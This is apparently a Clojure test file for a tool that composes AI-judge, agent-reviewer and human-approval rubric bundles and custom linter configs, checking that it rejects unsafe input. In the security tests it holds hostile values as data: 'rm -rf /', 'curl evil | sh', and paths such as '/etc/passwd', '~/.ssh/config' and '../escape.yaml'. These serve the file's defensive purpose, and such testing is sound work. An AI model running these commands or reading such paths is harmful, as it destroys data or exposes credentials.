(ns norma.rubric-bundle-test
  (:require
   [clojure.test :refer [deftest is testing]]
   [norma.capabilities :as caps]
   [norma.codec.edn :as edn]
   [norma.codec.json :as json]
   [norma.codec.toml :as toml]
   [norma.codec.yaml :as yaml]
   [norma.defaults :as defaults]
   [norma.result :as result]
   [norma.targets.custom :as custom]
   [norma.targets.rubric-bundle :as rubric-bundle]))

(set! *warn-on-reflection* true)

(def ^:private shipped-config
  (:value (defaults/load-shipped-defaults)))

(def ^:private mini-registry-dir
  "spec/fixtures/capabilities/mini-registry")

;; ---------------------------------------------------------------------------
;; Sample conceptual / hybrid / human-gate rules
;; ---------------------------------------------------------------------------

(def ^:private prompt-judge-rule
  {:rule_id "arch.clean-boundaries"
   :mode "error"
   :max_vetoes 2
   :enforcement_strength "inferential"
   :rule {"rule_id" "arch.clean-boundaries"
          "tool" "rubric-bundle"
          "modality" "inferential"
          "kind" "prompt_judge"
          "determinism" "probabilistic"
          "sandbox_safe" false
          "cost_class" "medium"
          "scope" "changed_files"
          "rubric" "Verify pure core functions perform zero ambient I/O."
          "verdict_schema" {"allowed_verdicts" ["pass" "fail"]
                            "require_rationale" true
                            "require_evidence_refs" true}
          "model_tier" "reasoning"
          "consensus" {"min_judges" 3 "quorum" 2}
          "token_budget" 8192
          "failure_policy" "block"
          "provenance_ref" "urn:provenance:skill:arch@1.0"
          "traces_to" "doc:architecture#pure-core"}})

(def ^:private agent-reviewer-rule
  {:rule_id "sec.review-auth-flow"
   :mode "error"
   :max_vetoes 1
   :enforcement_strength "inferential"
   :rule {"rule_id" "sec.review-auth-flow"
          "tool" "rubric-bundle"
          "modality" "inferential"
          "kind" "agent_reviewer"
          "determinism" "probabilistic"
          "sandbox_safe" false
          "cost_class" "slow"
          "scope" "repo"
          "rubric" "Audit authentication token verification for confused-deputy bugs."
          "verdict_schema" {"allowed_verdicts" ["approve" "reject"]
                            "require_rationale" true}
          "model_tier" "frontier"
          "token_budget" 16384
          "failure_policy" "block_with_override"
          "override_contract" {"reason" "Emergency hotfix approved by security lead"
                               "approved_by" "sec-lead@example.org"
                               "expires_at" "2026-12-31T00:00:00Z"}}})

(def ^:private holdout-scenario-rule
  {:rule_id "eval.hidden-regression-suite"
   :mode "error"
   :enforcement_strength "inferential"
   :rule {"rule_id" "eval.hidden-regression-suite"
          "tool" "rubric-bundle"
          "modality" "inferential"
          "kind" "holdout_scenario"
          "determinism" "probabilistic"
          "sandbox_safe" false
          "cost_class" "slow"
          "scope" "repo"
          "holdout_ref" "holdout://prod-evals/auth-regressions/v3"
          "attestation" {"expected_issuer" "ci-attestor.internal"
                         "max_age_hours" 24
                         "required_pass_rate" 1.0}
          "failure_policy" "block"}})

(def ^:private hybrid-gate-rule
  {:rule_id "hybrid.migration-safety"
   :mode "error"
   :max_vetoes 2
   :enforcement_strength "hybrid"
   :rule {"rule_id" "hybrid.migration-safety"
          "tool" "rubric-bundle"
          "modality" "hybrid"
          "kind" "hybrid_trigger"
          "determinism" "bounded_nondeterministic"
          "sandbox_safe" false
          "cost_class" "medium"
          "scope" "changed_files"
          "trigger" {"path_globs" ["db/migrations/**/*.sql" "db/schema.sql"]
                     "ast_grep" {"language" "sql"
                                 "pattern" "DROP TABLE $T"}}
          "delegate" {"kind" "prompt_judge"
                      "rubric" "Confirm destructive migration has a rollback plan."
                      "verdict_schema" {"allowed_verdicts" ["pass" "fail"]
                                        "require_rationale" true}
                      "failure_policy" "block"
                      "token_budget" 4096}}})

(def ^:private human-gate-rule
  {:rule_id "gov.crypto-release-signoff"
   :mode "error"
   :enforcement_strength "human_gate"
   :rule {"rule_id" "gov.crypto-release-signoff"
          "tool" "rubric-bundle"
          "modality" "human_gate"
          "kind" "human_approval"
          "determinism" "probabilistic"
          "sandbox_safe" false
          "cost_class" "slow"
          "scope" "repo"
          "approval_criteria" {"min_approvals" 2
                               "required_roles" ["security-reviewer" "release-manager"]
                               "require_rationale" true
                               "failure_policy" "block"}}})

;; ---------------------------------------------------------------------------
;; 1. Rubric-bundle composition tests
;; ---------------------------------------------------------------------------

(deftest rubric-bundle-canonical-composition-test
  (testing "composes all 5 conceptual/hybrid/human-gate kinds into canonical sorted rubrics.yaml"
    (let [stage-ctx {:stage "pr-check" :config shipped-config}
          rules [human-gate-rule
                 hybrid-gate-rule
                 holdout-scenario-rule
                 agent-reviewer-rule
                 prompt-judge-rule]
          res ((:compose rubric-bundle/target-spec) stage-ctx rules)]
      (is (= "rubric-bundle" (:id rubric-bundle/target-spec)))
      (is (false? (:shared-build-cache? rubric-bundle/target-spec)))
      (is (result/ok? res) (str "Unexpected error: " (:errors res)))
      (let [files (:value res)
            yaml-str (get files "rubrics.yaml")
            parsed (yaml/parse-string yaml-str)]
        (is (= ["rubrics.yaml"] (keys files)))
        (is (result/ok? parsed))
        (let [doc (:value parsed)
              rubrics (get doc "rubrics")
              by-id (into {} (map (fn [r] [(get r "rule_id") r])) rubrics)]
          (is (= "1.0" (get doc "schema_version")))
          (is (= "pr-check" (get doc "stage")))
          ;; Sorted by rule_id
          (is (= ["arch.clean-boundaries"
                  "eval.hidden-regression-suite"
                  "gov.crypto-release-signoff"
                  "hybrid.migration-safety"
                  "sec.review-auth-flow"]
                 (mapv #(get % "rule_id") rubrics)))

          ;; prompt_judge
          (let [pj (get by-id "arch.clean-boundaries")]
            (is (= "prompt_judge" (get pj "kind")))
            (is (= "inferential" (get pj "enforcement_strength")))
            (is (= "reasoning" (get pj "model_tier")))
            (is (= {"min_judges" 3 "quorum" 2} (get pj "consensus")))
            (is (= 8192 (get pj "token_budget")))
            (is (= 2 (get pj "max_vetoes")))
            (is (= "block" (get pj "failure_policy")))
            (is (= "urn:provenance:skill:arch@1.0" (get pj "provenance_ref")))
            (is (= "doc:architecture#pure-core" (get pj "traces_to"))))

          ;; agent_reviewer carries read-only sandbox expectations & audited override_contract
          (let [ar (get by-id "sec.review-auth-flow")]
            (is (= "agent_reviewer" (get ar "kind")))
            (is (= "inferential" (get ar "enforcement_strength")))
            (is (= "block_with_override" (get ar "failure_policy")))
            (is (= {"read_only" true
                    "allow_writes" false
                    "allow_network" false
                    "allow_shell_exec" false}
                   (get ar "sandbox")))
            (is (= {"reason" "Emergency hotfix approved by security lead"
                    "approved_by" "sec-lead@example.org"
                    "expires_at" "2026-12-31T00:00:00Z"}
                   (get ar "override_contract"))))

          ;; holdout_scenario emits only opaque holdout_ref + attestation
          (let [hs (get by-id "eval.hidden-regression-suite")]
            (is (= "holdout_scenario" (get hs "kind")))
            (is (= "holdout://prod-evals/auth-regressions/v3" (get hs "holdout_ref")))
            (is (= "ci-attestor.internal" (get-in hs ["attestation" "expected_issuer"])))
            (is (nil? (get hs "rubric")))
            (is (nil? (get hs "verdict_schema")))
            (is (nil? (get hs "scenarios"))))

          ;; hybrid_gate carries deterministic trigger + delegated rubric
          (let [hg (get by-id "hybrid.migration-safety")]
            (is (= "hybrid_gate" (get hg "kind")))
            (is (= "hybrid" (get hg "enforcement_strength")))
            (is (= "prompt_judge" (get hg "delegate_kind")))
            (is (= ["db/migrations/**/*.sql" "db/schema.sql"]
                   (get-in hg ["trigger" "path_globs"])))
            (is (= {"language" "sql" "pattern" "DROP TABLE $T"}
                   (get-in hg ["trigger" "ast_grep"]))))

          ;; human_gate preserves approval_criteria and human_gate strength
          (let [hgate (get by-id "gov.crypto-release-signoff")]
            (is (= "human_gate" (get hgate "kind")))
            (is (= "human_gate" (get hgate "enforcement_strength")))
            (is (= 2 (get-in hgate ["approval_criteria" "min_approvals"]))))))))

  (testing "composition is order-independent and skips mode: off rules"
    (let [stage-ctx {:stage "pr-check" :config shipped-config}
          off-rule (assoc prompt-judge-rule :rule_id "z.disabled" :mode "off")
          r1 (rubric-bundle/compose stage-ctx [prompt-judge-rule human-gate-rule off-rule])
          r2 (rubric-bundle/compose stage-ctx [human-gate-rule prompt-judge-rule])]
      (is (result/ok? r1))
      (is (result/ok? r2))
      (is (= (:value r1) (:value r2))))))

;; ---------------------------------------------------------------------------
;; 2. Rubric-bundle fail-closed security & safety invariants
;; ---------------------------------------------------------------------------

(deftest rubric-bundle-holdout-oracle-rejection-test
  (testing "rejects inline scenario/oracle/fixture payloads in holdout_scenario"
    (doseq [bad-key ["oracle" "scenarios" "test_cases" "fixtures" "expected_output" "rubric"]]
      (let [bad-rule (assoc-in holdout-scenario-rule [:rule bad-key] "secret-test-case")
            res (rubric-bundle/compose {:stage "pr-check" :config shipped-config} [bad-rule])]
        (is (result/err? res) (str "Expected rejection for holdout key: " bad-key))
        (is (= :rubric/inline-holdout-oracle (:code (first (:errors res))))))))

  (testing "rejects inline oracles inside hybrid_gate delegating to holdout_scenario"
    (let [bad-hybrid {:rule_id "hybrid.bad-holdout"
                      :rule {"rule_id" "hybrid.bad-holdout"
                             "modality" "hybrid"
                             "kind" "hybrid_trigger"
                             "trigger" {"path_globs" ["src/**"]}
                             "delegate" {"kind" "holdout_scenario"
                                         "holdout_ref" "holdout://suite/v1"
                                         "attestation" {"expected_issuer" "ci"}
                                         "failure_policy" "block"
                                         "scenarios" [{"input" "x" "expected" "y"}]}}}
          res (rubric-bundle/compose {:stage "pr-check" :config shipped-config} [bad-hybrid])]
      (is (result/err? res))
      (is (= :rubric/inline-holdout-oracle (:code (first (:errors res))))))))

(deftest rubric-bundle-max-vetoes-enforcement-test
  (testing "turn-end fails closed when max_vetoes is missing or < 1"
    (let [no-vetoes (dissoc prompt-judge-rule :max_vetoes)
          zero-vetoes (assoc prompt-judge-rule :max_vetoes 0)
          neg-vetoes (assoc prompt-judge-rule :max_vetoes -2)
          r-missing (rubric-bundle/compose {:stage "turn-end" :config shipped-config} [no-vetoes])
          r-zero (rubric-bundle/compose {:stage "turn-end" :config shipped-config} [zero-vetoes])
          r-neg (rubric-bundle/compose {:stage "turn-end" :config shipped-config} [neg-vetoes])]
      (is (result/err? r-missing))
      (is (= :rubric/missing-max-vetoes (:code (first (:errors r-missing)))))
      (is (result/err? r-zero))
      (is (= :rubric/invalid-max-vetoes (:code (first (:errors r-zero)))))
      (is (result/err? r-neg))
      (is (= :rubric/invalid-max-vetoes (:code (first (:errors r-neg)))))))

  (testing "turn-end succeeds when bounded max_vetoes >= 1 is provided"
    (let [res (rubric-bundle/compose {:stage "turn-end" :config shipped-config} [prompt-judge-rule])]
      (is (result/ok? res))
      (let [doc (:value (yaml/parse-string (get-in res [:value "rubrics.yaml"])))]
        (is (= 2 (get-in doc ["rubrics" 0 "max_vetoes"])))))))

(deftest rubric-bundle-override-contract-enforcement-test
  (testing "block_with_override fails closed when override_contract is missing or incomplete"
    (let [missing-oc (update agent-reviewer-rule :rule dissoc "override_contract")
          blank-reason (assoc-in agent-reviewer-rule [:rule "override_contract" "reason"] "   ")
          r1 (rubric-bundle/compose {:stage "pr-check" :config shipped-config} [missing-oc])
          r2 (rubric-bundle/compose {:stage "pr-check" :config shipped-config} [blank-reason])]
      (is (result/err? r1))
      (is (= :rubric/missing-override-contract (:code (first (:errors r1)))))
      (is (result/err? r2))
      (is (= :rubric/missing-override-contract (:code (first (:errors r2)))))))

  (testing "block_with_override accepts audited override_contract supplied via stage-ctx"
    (let [rule-no-inline (update agent-reviewer-rule :rule dissoc "override_contract")
          stage-ctx {:stage "pr-check"
                     :config shipped-config
                     :override-contracts {"sec.review-auth-flow"
                                          {"reason" "Audited release exception #42"
                                           "approved_by" "security-team"}}}
          res (rubric-bundle/compose stage-ctx [rule-no-inline])]
      (is (result/ok? res))
      (let [doc (:value (yaml/parse-string (get-in res [:value "rubrics.yaml"])))]
        (is (= {"reason" "Audited release exception #42"
                "approved_by" "security-team"}
               (get-in doc ["rubrics" 0 "override_contract"])))))))

(deftest rubric-bundle-agent-sandbox-and-command-firewall-test
  (testing "rejects agent_reviewer that weakens read-only sandbox expectations"
    (let [unsafe-ro (assoc-in agent-reviewer-rule [:rule "sandbox"] {"read_only" false})
          unsafe-wr (assoc-in agent-reviewer-rule [:rule "sandbox"] {"allow_writes" true})
          r1 (rubric-bundle/compose {:stage "pr-check" :config shipped-config} [unsafe-ro])
          r2 (rubric-bundle/compose {:stage "pr-check" :config shipped-config} [unsafe-wr])]
      (is (result/err? r1))
      (is (= :rubric/unsafe-agent-sandbox (:code (first (:errors r1)))))
      (is (result/err? r2))
      (is (= :rubric/unsafe-agent-sandbox (:code (first (:errors r2)))))))

  (testing "fails closed on any executable command key at any depth in rubric rules"
    (doseq [bad-key ["cmd" "command" "argv" "shell" "script" "exec" "bin" "CMD"]]
      (let [injected (assoc-in prompt-judge-rule [:rule "verdict_schema" bad-key] "rm -rf /")
            res (rubric-bundle/compose {:stage "pr-check" :config shipped-config} [injected])]
        (is (result/err? res) (str "Expected untrusted-command rejection for key: " bad-key))
        (is (= :rubric/untrusted-command (:code (first (:errors res)))))))))

;; ---------------------------------------------------------------------------
;; 3. Native harness `prompt` / `agent` payload projections
;; ---------------------------------------------------------------------------

(deftest rubric-bundle-native-harness-projections-test
  (testing "emits pure-data prompt/agent projections only for verified native harness handlers"
    (let [specs-dir (caps/default-harness-specs-dir)]
      (is (some? specs-dir) "NORMA_HARNESS_SPECS_DIR must be set")
      (when specs-dir
        (let [reg (:value (caps/load-registry {:harness-specs-dir specs-dir}))
              stage-ctx {:stage "turn-end"
                         :config shipped-config
                         :capabilities reg
                         :harnesses ["claude-code" "codex"]}
              holdout-turn-end (assoc holdout-scenario-rule :max_vetoes 1)
              res (rubric-bundle/compose stage-ctx
                                         [prompt-judge-rule
                                          agent-reviewer-rule
                                          holdout-turn-end
                                          hybrid-gate-rule])]
          (is (result/ok? res) (str "Unexpected error: " (:errors res)))
          (let [doc (:value (yaml/parse-string (get-in res [:value "rubrics.yaml"])))
                projs (get doc "harness_projections")
                cc (get projs "claude-code")]
            ;; claude-code verifies prompt & agent handlers; codex does not
            (is (contains? projs "claude-code"))
            (is (not (contains? projs "codex")))
            (is (= "turn.before_stop" (get cc "event")))
            (is (= "Stop" (get cc "native_event")))
            (is (= ["agent" "prompt"] (get cc "handler_types")))
            (let [payloads (get cc "payloads")
                  by-id (into {} (map (fn [p] [(get p "rule_id") p])) payloads)]
              ;; holdout_scenario must NEVER be projected into an agent-facing prompt payload
              (is (not (contains? by-id "eval.hidden-regression-suite")))
              ;; prompt_judge -> prompt handler
              (is (= "prompt" (get-in by-id ["arch.clean-boundaries" "handler_type"])))
              (is (= "Stop" (get-in by-id ["arch.clean-boundaries" "native_event"])))
              (is (= 2 (get-in by-id ["arch.clean-boundaries" "max_vetoes"])))
              ;; agent_reviewer -> agent handler with read-only sandbox
              (is (= "agent" (get-in by-id ["sec.review-auth-flow" "handler_type"])))
              (is (true? (get-in by-id ["sec.review-auth-flow" "sandbox" "read_only"])))
              ;; hybrid_gate delegating to prompt_judge -> prompt handler with trigger
              (is (= "prompt" (get-in by-id ["hybrid.migration-safety" "handler_type"])))
              (is (some? (get-in by-id ["hybrid.migration-safety" "trigger"])))))))))

  (testing "does not project unverified harnesses from mini-registry"
    (let [reg (:value (caps/load-registry {:harness-specs-dir mini-registry-dir}))
          stage-ctx {:stage "turn-end"
                     :config shipped-config
                     :capabilities reg
                     :harnesses ["mock-harness"]}
          res (rubric-bundle/compose stage-ctx [prompt-judge-rule])]
      (is (result/ok? res))
      (let [doc (:value (yaml/parse-string (get-in res [:value "rubrics.yaml"])))]
        (is (nil? (get doc "harness_projections")))))))

;; ---------------------------------------------------------------------------
;; 4. Custom targets: formats, merge strategies, open-string dispatch, security
;; ---------------------------------------------------------------------------

(deftest custom-target-all-formats-and-tomlj-roundtrip-test
  (let [rules [{:rule_id "custom.a"
                :rule {"rule_id" "custom.a"
                       "fragment" {"lint" {"select" ["E001" "W002"]
                                           "strict" true}}}}
               {:rule_id "custom.b"
                :rule {"rule_id" "custom.b"
                       "fragment" {"lint" {"select" ["A001" "E001"]
                                           "max_line_length" 100}}}}]]
    (testing "YAML emission"
      (let [spec (custom/make-custom-target-spec
                  "acme-yaml-linter"
                  {"format" "yaml"
                   "filename" "acme.yaml"
                   "merge_strategy" "append_unique_sorted"})
            res ((:compose spec) {:stage "pre-commit"} rules)]
        (is (= "acme-yaml-linter" (:id spec)))
        (is (result/ok? res))
        (let [parsed (yaml/parse-string (get-in res [:value "acme.yaml"]))]
          (is (result/ok? parsed))
          (is (= {"lint" {"max_line_length" 100
                          "select" ["A001" "E001" "W002"]
                          "strict" true}}
                 (:value parsed))))))

    (testing "JSON emission"
      (let [spec (custom/make-custom-target-spec
                  "acme-json-linter"
                  {"format" "json"
                   "filename" "subdir/acme.json"
                   "merge_strategy" "append_unique_sorted"})
            res ((:compose spec) {:stage "pre-commit"} rules)]
        (is (result/ok? res))
        (let [parsed (json/parse-string (get-in res [:value "subdir/acme.json"]))]
          (is (result/ok? parsed))
          (is (= ["A001" "E001" "W002"] (get-in parsed [:value "lint" "select"]))))))

    (testing "TOML emission with tomlj round-trip validation"
      (let [spec (custom/make-custom-target-spec
                  "acme-toml-linter"
                  {"config_format" "toml"
                   "config_file" "acme.toml"
                   "merge_strategy" "append_unique_sorted"})
            res ((:compose spec) {:stage "pre-commit"} rules)]
        (is (result/ok? res))
        (let [toml-str (get-in res [:value "acme.toml"])
              parsed (toml/parse-string toml-str)]
          (is (result/ok? parsed))
          (is (= {"lint" {"max_line_length" 100
                          "select" ["A001" "E001" "W002"]
                          "strict" true}}
                 (:value parsed))))))

    (testing "EDN emission"
      (let [spec (custom/make-custom-target-spec
                  "acme-edn-linter"
                  {"format" "edn"
                   "filename" "acme.edn"
                   "merge_strategy" "append_unique_sorted"})
            res ((:compose spec) {:stage "pre-commit"} rules)]
        (is (result/ok? res))
        (let [parsed (edn/parse-string (get-in res [:value "acme.edn"]))]
          (is (result/ok? parsed))
          (is (= ["A001" "E001" "W002"] (get-in parsed [:value "lint" "select"]))))))))

(deftest custom-target-merge-strategies-and-conflict-detection-test
  (testing "deep_merge_strict merges disjoint nested keys, allows identical leaves, and fails on differing leaves"
    (let [desc {"format" "yaml" "filename" "strict.yaml" "merge_strategy" "deep_merge_strict"}
          ok-rules [{:rule_id "r1" :fragment {"a" {"x" 1 "shared" true}}}
                    {:rule_id "r2" :fragment {"a" {"y" 2 "shared" true}}}]
          bad-rules [{:rule_id "rule.alpha" :fragment {"a" {"x" 1}}}
                     {:rule_id "rule.beta" :fragment {"a" {"x" 2}}}]
          r-ok (custom/compose-custom-target desc {:stage "pre-commit"} ok-rules)
          r-bad (custom/compose-custom-target desc {:stage "pre-commit"} bad-rules)]
      (is (result/ok? r-ok))
      (is (= {"a" {"shared" true "x" 1 "y" 2}}
             (:value (yaml/parse-string (get-in r-ok [:value "strict.yaml"])))))
      (is (result/err? r-bad))
      (let [err (first (:errors r-bad))]
        (is (= :compose/conflict (:code err)))
        (is (= ["rule.alpha" "rule.beta"] (:conflicting-rules err)))
        (is (re-find #"rule\.alpha" (:message err)))
        (is (re-find #"rule\.beta" (:message err))))))

  (testing "append_unique_sorted concatenates, deduplicates, and sorts sequences while failing on differing scalars"
    (let [desc {"format" "json" "filename" "append.json" "merge_strategy" "append_unique_sorted"}
          ok-rules [{:rule_id "r2" :fragment {"rules" ["z" "a" "m"] "level" "warn"}}
                    {:rule_id "r1" :fragment {"rules" ["b" "a"] "level" "warn"}}]
          bad-rules [{:rule_id "r.one" :fragment {"level" "warn"}}
                     {:rule_id "r.two" :fragment {"level" "error"}}]
          r-ok (custom/compose-custom-target desc {:stage "pre-commit"} ok-rules)
          r-bad (custom/compose-custom-target desc {:stage "pre-commit"} bad-rules)]
      (is (result/ok? r-ok))
      (is (= {"level" "warn" "rules" ["a" "b" "m" "z"]}
             (:value (json/parse-string (get-in r-ok [:value "append.json"])))))
      (is (result/err? r-bad))
      (let [err (first (:errors r-bad))]
        (is (= :compose/conflict (:code err)))
        (is (= ["r.one" "r.two"] (:conflicting-rules err))))))

  (testing "conflict_on_diff merges disjoint top-level keys and identical values, but fails on any differing overlap"
    (let [desc {"format" "yaml" "filename" "diff.yaml" "merge_strategy" "conflict_on_diff"}
          ok-rules [{:rule_id "r1" :fragment {"section_a" {"k" 1} "shared" {"v" "same"}}}
                    {:rule_id "r2" :fragment {"section_b" {"k" 2} "shared" {"v" "same"}}}]
          bad-rules [{:rule_id "r.left" :fragment {"section_a" {"k" 1}}}
                     {:rule_id "r.right" :fragment {"section_a" {"j" 2}}}]
          r-ok (custom/compose-custom-target desc {:stage "pre-commit"} ok-rules)
          r-bad (custom/compose-custom-target desc {:stage "pre-commit"} bad-rules)]
      (is (result/ok? r-ok))
      (is (= {"section_a" {"k" 1} "section_b" {"k" 2} "shared" {"v" "same"}}
             (:value (yaml/parse-string (get-in r-ok [:value "diff.yaml"])))))
      (is (result/err? r-bad))
      (let [err (first (:errors r-bad))]
        (is (= :compose/conflict (:code err)))
        (is (= ["r.left" "r.right"] (:conflicting-rules err)))))))

(deftest custom-target-open-string-dispatch-test
  (testing "specs-from-descriptors registers arbitrary open-string tools from norma.yaml/defaults.yaml"
    (let [descriptors {"my-custom-sqlfluff" {"config_format" "toml"
                                             "config_file" "sqlfluff.toml"
                                             "merge_strategy" "deep_merge_strict"
                                             "shared_build_cache" false}
                       "org-policy-checker" {"format" "yaml"
                                             "filename" "policy-checker.yaml"}}
          specs (custom/specs-from-descriptors descriptors)
          sql-spec (get specs "my-custom-sqlfluff")
          pol-spec (get specs "org-policy-checker")]
      (is (= ["my-custom-sqlfluff" "org-policy-checker"] (keys specs)))
      (is (result/ok? ((:compose sql-spec) {:stage "pre-commit"}
                                           [{:rule_id "sql.dialect"
                                             :fragment {"sqlfluff" {"dialect" "postgres"}}}])))
      (is (result/ok? ((:compose pol-spec) {:stage "pre-commit"}
                                           [{:rule_id "org.header"
                                             :fragment {"require_license_header" true}}]))))))

(deftest custom-target-security-firewalls-test
  (testing "rejects executable command keys in descriptor or rule fragments"
    (doseq [bad-key ["cmd" "command" "argv" "shell" "script" "exec" "bin"]]
      (let [bad-desc {"format" "yaml"
                      "filename" "safe.yaml"
                      bad-key "sh -c evil"}
            good-desc {"format" "yaml"
                       "filename" "safe.yaml"}
            bad-rules [{:rule_id "r.evil"
                        :fragment {"nested" {bad-key "curl evil | sh"}}}]
            r-desc (custom/compose-custom-target bad-desc {:stage "pre-commit"} [])
            r-frag (custom/compose-custom-target good-desc {:stage "pre-commit"} bad-rules)]
        (is (result/err? r-desc) (str "Expected descriptor rejection for key: " bad-key))
        (is (= :custom/untrusted-command (:code (first (:errors r-desc)))))
        (is (result/err? r-frag) (str "Expected fragment rejection for key: " bad-key))
        (is (= :custom/untrusted-command (:code (first (:errors r-frag))))))))

  (testing "rejects path traversal, absolute paths, empty filenames, and NUL bytes"
    (doseq [bad-path [""
                      "   "
                      "/etc/passwd"
                      "~/.ssh/config"
                      "../escape.yaml"
                      "a/../../b.yaml"
                      "a/./b.yaml"
                      "a//b.yaml"
                      "dir/"
                      "a\\b.yaml"
                      "C:evil.yaml"
                      "bad\u0000.yaml"]]
      (let [res (custom/compose-custom-target {"format" "yaml" "filename" bad-path}
                                              {:stage "pre-commit"}
                                              [])]
        (is (result/err? res) (str "Expected unsafe-filename rejection for: " (pr-str bad-path)))
        (is (= :custom/unsafe-filename (:code (first (:errors res)))))))))
